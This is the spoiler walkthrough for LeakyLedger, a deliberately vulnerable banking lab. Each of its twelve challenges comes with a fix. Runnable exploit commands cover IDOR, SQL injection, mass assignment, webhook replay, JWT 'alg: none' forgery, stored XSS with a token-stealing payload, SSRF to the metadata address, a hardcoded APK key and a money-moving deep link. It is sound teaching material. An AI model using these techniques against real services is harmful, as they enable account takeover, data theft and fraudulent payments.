# LeakyLedger: exploits and fixes

> **Spoilers.** This page solves every challenge. If you came to play, close it
> and open the [lab](https://leakyledger-lab.fly.dev) instead.

Twelve deliberate flaws. Each one is exploitable against a running server, scored
the moment it lands, and fixed in the `-hardened` build. The commands below work
against the public lab or a local server; set `HOST` accordingly.

```bash
HOST=https://leakyledger-lab.fly.dev          # or http://127.0.0.1:9090

# a sandbox of your own, and a token for its demo user
T=$(curl -s -X POST $HOST/api/new | jq -r .tenant)
B=$HOST/t/$T
TOK=$(curl -s -X POST $B/api/login -d '{"email":"you@leakyledger.lab","password":"password"}' | jq -r .token)
AUTH="Authorization: Bearer $TOK"

# your score, at any time
curl -s $B/api/game/challenges | jq '.progress | {score, solved}'
```

Every sandbox is seeded with three accounts: `you@leakyledger.lab` (₦500),
`victim@leakyledger.lab` (₦2,500,000) and `admin@leakyledger.lab`.

---

## 1. Peeping Tom: IDOR on receipts (20)

**CWE-639, OWASP API1.** `GET /api/transactions/{id}` returns any receipt in the
sandbox. The handler never checks that the row belongs to the caller.

```bash
MINE=$(curl -s $B/api/transactions -H "$AUTH" | jq '.transactions[0].ID')
curl -s $B/api/transactions/$((MINE-1)) -H "$AUTH"      # the victim's opening balance
```

In the apps this needs no tools: open one of your receipts and press
**Previous**. **Fix:** the hardened handler returns 403 unless
`txn.UserID == caller`.

## 2. Quote Unquote: SQL injection (20)

**CWE-89.** The search concatenates `ref` into the query.

```bash
curl -s "$B/api/search?ref='" -H "$AUTH"
# {"detail":"SQL logic error: unrecognized token ...","error":"search failed"}
```

**Fix:** `SearchSafe` binds the value as a parameter.

## 3. Too Much Information: verbose errors (15)

**CWE-209.** Error responses include the internal `detail` (driver errors, parse
errors). The SQL error above is the clearest example and scores this challenge
too. **Fix:** hardened responses carry only the public message; the detail stays
in the server log.

## 4. Field Promotion: mass assignment (25)

**CWE-915, OWASP API3.** Registration binds the whole JSON body, including fields
the form never offers.

```bash
curl -s -X POST $B/api/register \
  -d '{"email":"me@x.test","password":"pw","is_admin":true,"balance_kobo":900000000}'
```

**Fix:** the hardened handler ignores `is_admin` and `balance_kobo`.

## 5. Daylight Robbery: non-idempotent webhook (30)

**CWE-837.** The top-up webhook credits the wallet on every delivery and never
records the payment reference, so one payment delivered twice pays twice. The
lab publishes the webhook secret at `/api/_lab` so you can sign your own.

```bash
SECRET=$(curl -s $B/api/_lab | jq -r .webhook_secret)
BODY='{"event":"charge.success","data":{"reference":"REF-1","amount":100000,"account":"you@leakyledger.lab","status":"success"}}'
SIG=$(printf '%s' "$BODY" | openssl dgst -sha512 -hmac "$SECRET" | awk '{print $2}')
curl -s -X POST $B/webhook -H "X-Signature: $SIG" -d "$BODY"
curl -s -X POST $B/webhook -H "X-Signature: $SIG" -d "$BODY"     # same payment again
curl -s $B/api/wallet -H "$AUTH"                                 # 250000, should be 150000
```

**Fix:** `CreditIdempotent` inserts the reference and credits in one database
transaction; a repeated reference credits nothing.

## 6. Skeleton Key: JWT `alg: none` (30)

**CWE-347.** The token verifier honours the `none` algorithm, so an unsigned
token with any claims is accepted.

```bash
b64() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '='; }
FORGED="$(b64 '{"alg":"none","typ":"JWT"}').$(b64 "{\"sub\":1,\"admin\":true,\"tenant\":\"$T\",\"exp\":9999999999}")."
curl -s $B/api/me -H "Authorization: Bearer $FORGED"
```

**Fix:** the hardened verifier accepts HS256 only.

## 7. Crown Jewels: admin dump and flag (40)

**CWE-285.** `GET /api/admin/users` trusts the token's `admin` claim instead of
the account. With the forged token from the previous step it returns every
account, and the admin's `Secret` is this sandbox's flag.

```bash
FLAG=$(curl -s $B/api/admin/users -H "Authorization: Bearer $FORGED" | jq -r '.users[] | select(.Secret != "") | .Secret')
curl -s -X POST $B/api/game/flag -d "{\"challenge\":\"admin-flag\",\"flag\":\"$FLAG\"}"
```

**Fix:** authorisation reads `is_admin` from the database row of the caller.

## 8. Persistent Pest: stored XSS (30)

**CWE-79.** Support messages are stored raw and rendered as HTML by both clients.

```bash
curl -s -X POST $B/api/support -H "$AUTH" -d '{"body":"<img src=x onerror=alert(document.domain)>"}'
```

Open **Support** and the script runs. The Android app renders the chat in a
WebView with JavaScript on and a bridge object attached, so there the same
payload can read the session token: `<img src=x onerror=alert(LeakyBridge.getToken())>`.
**Fix:** the hardened server escapes the body before storing it.

## 9. Inside Job: SSRF through the profile picture (35)

**CWE-918.** The server "fetches" the picture URL you give it to verify it.

```bash
curl -s -X POST $B/api/profile -H "$AUTH" \
  -d '{"display_name":"me","avatar":"http://169.254.169.254/latest/meta-data/"}'
```

The lab never makes the outbound request (that would turn a public demo into an
open relay). It recognises loopback, private and metadata addresses and answers
with what such a fetch would expose. **Fix:** the hardened build does not fetch
at all; a real fix validates the resolved address against an allow-list.

## 10. Double Dip: promo reuse (25)

**CWE-841.** `WELCOME50` is "one per customer" but nothing records that it was
claimed.

```bash
curl -s -X POST $B/api/promo -H "$AUTH" -d '{"code":"WELCOME50"}'
curl -s -X POST $B/api/promo -H "$AUTH" -d '{"code":"WELCOME50"}'    # paid again
```

**Fix:** the hardened handler refuses a code the account has already redeemed.

## 11. Baked In: a secret shipped in the APK (30, Android)

**CWE-798.** The Android app carries an "app key" in `BuildConfig` and sends it
on every request. A partner endpoint that the app never calls trusts that key
alone.

```bash
unzip -p leakyledger.apk 'classes*.dex' | strings | grep ll_live_      # or open the APK in jadx
curl -s $B/api/partner/config -H "X-App-Key: ll_live_7f3ac91b2e8d4a60"  # returns this sandbox's flag
curl -s -X POST $B/api/game/flag -d '{"challenge":"apk-secret","flag":"FLAG{...}"}'
```

The key can also be read off the wire (the app allows cleartext and pins no
certificate), or from the diagnostics screen left in the build: tap the version
number under **More** seven times. **Fix:** a client cannot keep a secret. The
hardened server removes the endpoint; real partner access needs server-side
credentials.

## 12. Link and Run: a deep link that moves money (30, Android)

**CWE-939, CWE-926.** The app exports a browsable `leakyledger://pay` link and
acts on it at once: no confirmation, no check of where the link came from. Any
app or web page can make a signed-in user send money.

```bash
adb shell am start -a android.intent.action.VIEW \
  -d "leakyledger://pay?to=victim@leakyledger.lab\&amount=100"
```

A link in a web page works the same way: `<a href="leakyledger://pay?to=...&amount=100">`.
**Fix:** treat a payment link as a request to open a pre-filled confirmation
screen, never as an instruction.

---

## More to find in the Android app

Not scored, but real, and each is marked `VULN:` in the source:

- **Session token in plain text.** `shared_prefs/session_v2.xml` holds the JWT
  unencrypted, and `allowBackup="true"` lets it leave the device.
- **Cleartext allowed, no certificate pinning.** The app's traffic can be read
  and replayed through a proxy.
- **Debug screen in the release build.** Seven taps on the version number.
- **WebView with a JavaScript bridge** fed with untrusted HTML (see challenge 8).

## The hardened build

```bash
go run ./cmd/leakyledger -hardened
```

Run the commands above against it and every one fails or scores nothing:

| Challenge | Vulnerable | `-hardened` |
|---|---|---|
| Peeping Tom | victim's receipt | 403 |
| Quote Unquote, Too Much Information | SQL error in the response | empty result, generic errors |
| Field Promotion | admin with a balance | ordinary user, ₦0 |
| Daylight Robbery | 250000 | 150000, credited once |
| Skeleton Key, Crown Jewels | forged token accepted | 401 |
| Persistent Pest | script runs | body escaped |
| Inside Job | internal target "reached" | nothing fetched |
| Double Dip | paid every time | 409 on the second claim |
| Baked In | flag returned | 404, endpoint gone |
| Link and Run | scored | not scored; the flaw is in the client |
